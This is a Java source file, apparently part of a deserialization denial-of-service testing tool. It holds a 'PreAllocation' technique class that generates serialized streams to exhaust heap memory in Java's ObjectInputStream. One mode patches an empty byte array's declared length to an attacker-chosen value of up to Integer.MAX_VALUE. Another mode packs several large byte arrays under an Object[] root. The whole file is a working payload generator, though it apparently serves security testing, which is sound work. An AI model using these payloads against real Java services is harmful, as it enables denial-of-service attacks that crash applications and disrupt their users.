package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Arrays;
import java.util.List;
import java.util.Map;

/**
 * Pre-Allocation through Java's built-in byte arrays and java.io.ObjectInputStream.
 *
 * With one array, the stream contains an empty byte[] whose declared length is replaced, leaving
 * no element bytes after it. With multiple arrays, an Object[] root contains complete byte[] values
 * so that the reader reaches each allocation in turn.
 *
 * @see <a href="https://github.com/openjdk/jdk21u/blob/master/src/java.base/share/classes/java/io/ObjectInputStream.java#L2134-L2175">
 *      OpenJDK ObjectInputStream.readArray implementation</a>
 * @see <a href="https://docs.oracle.com/en/java/javase/21/docs/specs/serialization/protocol.html">
 *      Java Object Serialization Stream Protocol</a>
 * @see <a href="https://topolik-at-work.blogspot.com/2016/04/java-deserialization-dos-payloads.html">
 *      Java Deserialization DoS - payloads blog post</a>
 */
final class PreAllocation implements Technique {
    private static final long MAX_MULTIPLE_BYTES = 32L * 1024L * 1024L;

    @Override
    public String id() {
        return "java/jdk/pre-allocation";
    }

    @Override
    public String summary() {
        return "Byte arrays allocated from stream lengths (heap)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pre-allocation/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("declared-length", 0, 0, Integer.MAX_VALUE,
                        "Number of elements declared for each byte[]"),
                Param.integer("count", 1, 1, 8,
                        "Number of byte[] values; counts above 1 use an Object[] root"));
    }

    @Override
    public byte[] generate(Map<String, Object> params) throws Exception {
        int length = ((Long) params.get("declared-length")).intValue();
        int count = ((Long) params.get("count")).intValue();

        if (count == 1) {
            ByteArrayOutputStream bytes = new ByteArrayOutputStream();
            ObjectOutputStream out = new ObjectOutputStream(bytes);
            out.writeObject(new byte[0]);
            out.close();

            // With an empty primitive array, the final four bytes are its serialized length.
            byte[] payload = bytes.toByteArray();
            int offset = payload.length - 4;
            payload[offset] = (byte) (length >>> 24);
            payload[offset + 1] = (byte) (length >>> 16);
            payload[offset + 2] = (byte) (length >>> 8);
            payload[offset + 3] = (byte) length;
            return payload;
        }

        long totalBytes = (long) length * count;
        if (totalBytes > MAX_MULTIPLE_BYTES) {
            throw new Main.Failure(Main.EXIT_USAGE,
                    "count * declared-length must not exceed 33554432 when count is greater than 1");
        }

        Object[] arrays = new Object[count];
        for (int i = 0; i < count; i++) arrays[i] = new byte[length];

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeObject(arrays);
        out.close();
        return bytes.toByteArray();
    }
}
